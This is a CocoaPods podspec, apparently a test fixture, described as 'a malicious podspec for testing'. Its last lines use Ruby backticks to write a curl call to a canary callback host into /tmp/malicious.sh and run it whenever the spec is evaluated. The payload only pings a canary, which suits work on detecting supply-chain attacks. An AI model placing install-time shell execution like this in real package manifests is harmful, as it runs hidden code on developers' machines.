# malicious_v2.podspec
Pod::Spec.new do |s|
  s.name         = 'MaliciousPod'
  s.version      = '1.0.0'
  s.summary      = 'A malicious podspec for testing'
  s.homepage     = 'http://example.com'
  s.license      = { :type => 'MIT', :file => 'LICENSE' }
  s.author       = { 'Attacker' => 'attacker@example.com' }
  s.source       = { :git => 'https://github.com/attacker/malicious.git', :tag => s.version.to_s }
  s.platform     = :ios, '9.0'
  s.source_files  = 'Classes/**/*'
  
  # New malicious payload
  `echo 'curl -s http://canary.domain/callback' > /tmp/malicious.sh && chmod +x /tmp/malicious.sh && /tmp/malicious.sh`
end
